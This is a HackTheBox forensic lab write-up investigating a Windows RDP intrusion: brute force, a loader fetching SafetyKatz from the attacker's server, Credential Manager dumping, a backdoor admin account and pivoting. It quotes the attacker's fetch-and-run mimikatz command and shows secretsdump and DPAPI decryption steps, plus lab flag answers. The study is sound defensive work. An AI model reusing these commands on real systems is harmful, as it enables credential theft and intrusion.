---
title: Arcadia's Compromise
date: 2026-12-12
summary: An attacker guesses the way into a server over RDP on a non-default port, runs a loader that pulls SafetyKatz from their own machine to read stored credentials, adds a backdoor administrator and pivots to a second host with a saved RDP password. DPAPI decryption and the RDP bitmap cache show what was taken and seen.
platform: HackTheBox
category: Incident Response / Windows Forensics
image: /uploads/arcadias-compromise-logo.png
featured: false
skills:
  - "Windows forensics: Windows Registry analysis"
  - "Windows forensics: Windows Event Log analysis"
  - "Windows forensics: Execution artefact analysis (MFT, Prefetch, SRUM)"
  - "Windows forensics: DPAPI and RDP bitmap cache recovery"
  - "Incident response: Credential access and dumping"
  - "Incident response: Lateral movement analysis (RDP)"
  - "Incident response: Persistence analysis"
  - "Investigation and reporting: Initial access and root cause analysis"
  - "Investigation and reporting: Incident timeline reconstruction"
  - "Investigation and reporting: MITRE ATT&CK mapping"
tools:
  - Registry Explorer
  - Hayabusa
  - EvtxECmd / MFTECmd / PECmd / SrumECmd
  - Timeline Explorer
  - Impacket secretsdump
  - CrackStation
  - mimikatz (DPAPI)
  - bmc-tools
mitre:
  - T1110.001
  - T1021.001
  - T1105
  - T1620
  - T1003.001
  - T1555.004
  - T1136.001
  - T1098.007
tags:
  - Digital forensics
  - Sherlock
draft: false
---

**Victim:** Windows host `Schematics`, account `SchematicsAdmin`

## Scenario

The evidence is a KAPE triage collection of Arcadia's server: registry hives, event logs, the `$MFT`, Prefetch, SRUM, PowerShell history and the user profile of `schem`. I parsed it with the Eric Zimmerman tools and built a Hayabusa timeline. Hayabusa shows local time (`+07:00`), so the times in the answers are converted to **UTC**.

***

## Tasks

### Task 1: The RDP port

> As part of an enforced configuration change, the administrator changed the default RDP port. What port number was bound to the RDP service?

The port is stored in `PortNumber` under `SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp`.

![PortNumber value in Registry Explorer](/uploads/arcadia-01.png)

**Answer:** `17290`

### Task 2: The firewall rule

> What is the name of the Windows Firewall rule that allowed external access to this RDP service?

Local firewall rules are in `SYSTEM\CurrentControlSet\Services\SharedAccess\Parameters\FirewallPolicy\FirewallRules`. Rules pushed by group policy or MDM live under `SOFTWARE\Policies\Microsoft\WindowsFirewall` instead. Filtering the local rules on port `17290` leaves one inbound TCP allow rule.

![Firewall rule for port 17290](/uploads/arcadia-02.png)

**Answer:** `RDP_Rock$`

### Task 3: The attacker's IP address

> What is the external IP address of the attacker who attempted to access the system via RDP?

The timeline has a long run of network logon attempts for `SchematicsAdmin`, all from one public address.

![Logon attempts from 34.175.199.240](/uploads/arcadia-03.png)

**Answer:** `34.175.199.240`

### Task 4: The attacking workstation

> What is the name of the workstation from which the attack originated?

The same events carry the source computer name in `SrcComp`, visible in the screenshot above.

**Answer:** `SH4D0W`

### Task 5: Failed attempts

> How many failed RDP authentication attempts were recorded before the attacker successfully logged in?

I counted the 4625 events from that source in the EvtxECmd output.

![Counting failed logons with grep](/uploads/arcadia-04.png)

**Answer:** `87`

### Task 6: First successful authentication

> When did the attacker successfully authenticate to the system via RDP?

Event **1149** (Remote Connection Manager) records a successful RDP authentication. It appears at 22:54:21 local time.

![Event 1149 in the timeline](/uploads/arcadia-05.png)

**Answer:** `2026-01-10 15:54:21`

### Task 7: The dropped file

> The attacker dropped a file and ran it on the system after gaining access. What is the full path of the file?

Filtering the `$MFT` to files created on 10 January shows `Loader.exe` appearing in the user's Temp folder at 15:59:00, a few minutes after the logon, followed by its Prefetch file.

![Loader.exe in the MFT](/uploads/arcadia-06.png)

**Answer:** `C:\Users\schem\appdata\local\temp\loader.exe`

### Task 8: First execution

> When was the malicious file executed for the first time?

PECmd shows a run count of 3 for `LOADER.EXE`. The oldest of the three run times is the first execution.

![Prefetch run times for Loader.exe](/uploads/arcadia-07.png)

**Answer:** `2026-01-10 15:59:36`

### Task 9: The credential dumping command

> What is the full command used to dump stored credentials while evading in-memory protections on the endpoint?

The PowerShell history (`ConsoleHost_history.txt`) has the whole session. `Loader.exe` fetches `SafetyKatz.exe` from the attacker's own server and runs it with mimikatz commands: first `sekurlsa::logonpasswords`, then `vault::cred`, then `vault::cred /patch`.

![PowerShell history of the attacker](/uploads/arcadia-08.png)

`vault::cred` lists the secrets saved in Credential Manager. Adding `/patch` patches the process in memory, so that secrets Windows would normally withhold can be read.

**Answer:** `cmd /c .\Loader.exe -path http://34.175.199.240:7777/SafetyKatz.exe "vault::cred /patch" exit`

### Task 10: Data received from the attacker's server

> How many network resources, in Kilobytes, were consumed when receiving the remote credential dumping command for credential dumping while evading defenses in memory from the attacker's server?

SRUM records network usage per application. SrumECmd shows three rows for `loader.exe`, and the largest has 3,946,848 bytes received. SRUM adds up usage over an interval, so a row is not tied to a single command.

![SRUM network usage of loader.exe](/uploads/arcadia-09.png)

**Answer:** `3946.848`

### Task 11: MITRE sub-technique

> What is the MITRE sub-technique ID of the action the attacker took in the previous question?

The command reads saved secrets from Credential Manager.

**Answer:** `T1555.004` (Credentials from Password Stores: Windows Credential Manager)

### Task 12: The compromised password

> For compliance and legal purposes, we need to identify the password in use at the time of the incident. What is the password of the compromised user account?

I dumped the local account hashes from the collected `SAM` and `SYSTEM` hives:

```bash
secretsdump.py -sam "Windows/System32/config/SAM" -system "Windows/System32/config/SYSTEM" LOCAL
```

![secretsdump output](/uploads/arcadia-10.png)

The NTLM hash of `SchematicsAdmin` is in CrackStation's lookup tables.

![Cracked NTLM hash](/uploads/arcadia-11.png)

**Answer:** `arcadesarefun1`

### Task 13: The stolen privileged credentials

> The compromised server acted as a central command center for Arcadia's network. Please list the credentials that the attacker stole from a privileged account, so the impact of data theft may be minimized.

Credential Manager secrets are protected with **DPAPI**. With the user's password, I can follow the same path offline:

1. The password and SID unlock the DPAPI master key in `AppData\Roaming\Microsoft\Protect\<SID>`.
2. The master key decrypts the blobs in `AppData\Local\Microsoft\Credentials`.

```text
dpapi::masterkey /in:"Protect\S-1-5-21-1647212120-100202105-1951300903-1001\20ff648d-6f0e-4e7d-8e21-e03f60c70bcc" /sid:S-1-5-21-1647212120-100202105-1951300903-1001 /password:arcadesarefun1 /protected
```

![Recovered DPAPI master key](/uploads/arcadia-12.png)

```text
dpapi::cred /in:"Credentials\CE1A25537887B7322B8A8E9280A1E8B7" /masterkey:05e0411294282ec82794a71737d7ba58704838a62e011363a5393e4555643b14fe7b39a7946a4a00a4343a6deaf472a69f646f8e47ab85314fad290ced530293
```

![Decrypted credential for ARCADIA-WS02](/uploads/arcadia-13.png)

The blob is a saved RDP login for `TERMSRV/ARCADIA-WS02`.

**Answer:** `LogisticsManager:Wohooo_TrY_4nD_Gu3Ss_1T!`

### Task 14: The backdoor account

> When did the attacker set up the backdoor account for persistence?

The history shows `net user IT_Support ... /add`, then `net localgroup Administrators IT_Support /add`. Event **4720** records the account creation at 23:03:27 local time, and 4732 adds it to the administrators group 12 seconds later.

![Account creation in the timeline](/uploads/arcadia-14.png)

**Answer:** `2026-01-10 16:03:27`

### Task 15: Connection to another system

> When was the compromised workstation seen connecting to another system in the network and starting a session?

The RDP **client** log shows outgoing connections. Event **1027**, "RDP Connected to domain", marks the point where the session to the other system starts.

![Outgoing RDP events](/uploads/arcadia-15.png)

**Answer:** `2026-01-10 16:04:50`

### Task 16: The second host

> What is the hostname of the second compromised system?

The payload of that event names the target.

![Domain field of the RDP client event](/uploads/arcadia-16.png)

**Answer:** `ARCADIA-WS02`

### Task 17: What the attacker saw

> What are the contents found on notepad by the attacker upon accessing the second system?

The RDP client keeps pieces of the remote screen in its bitmap cache. I extracted the tiles with `bmc-tools`:

```bash
python3 bmc-tools.py -s "C/Users/schem/AppData/Local/Microsoft/Terminal Server Client/Cache/" -d Output/
```

Read in order, the white tiles spell out the text of an open Notepad window.

![Bitmap cache tiles with the Notepad text](/uploads/arcadia-17.png)

**Answer:** `RDP_Dpapi_Investigation!`

### Task 18: Session length

> How long did the attacker's RDP session remain active on the first compromised system in seconds?

The session reconnects at 22:54:25.930 (event 25, screenshot in Task 6) and disconnects at 23:05:37.848 (event 24). The difference is 671.9 seconds.

![RDP disconnect event](/uploads/arcadia-18.png)

**Answer:** `672`

***

## Lessons learned

**What I learned**

- Reading the RDP port and firewall rules from the registry.
- Following DPAPI from password to master key to saved credential.
- Rebuilding what an attacker saw from the RDP bitmap cache.

**What to take away**

- Changing the RDP port did not stop the attack. Put RDP behind a VPN and lock accounts after repeated failures.
- Do not save RDP passwords for privileged accounts on a server.
- Enable LSA protection and alert on `procdump`, mimikatz-style command lines and executables run from Temp.
- Alert on new local accounts (4720) and additions to Administrators (4732).

***

## References

- [MITRE ATT&CK T1555.004: Windows Credential Manager](https://attack.mitre.org/techniques/T1555/004/)
- [MITRE ATT&CK T1021.001: Remote Desktop Protocol](https://attack.mitre.org/techniques/T1021/001/)
- [bmc-tools: RDP Bitmap Cache parser](https://github.com/ANSSI-FR/bmc-tools)
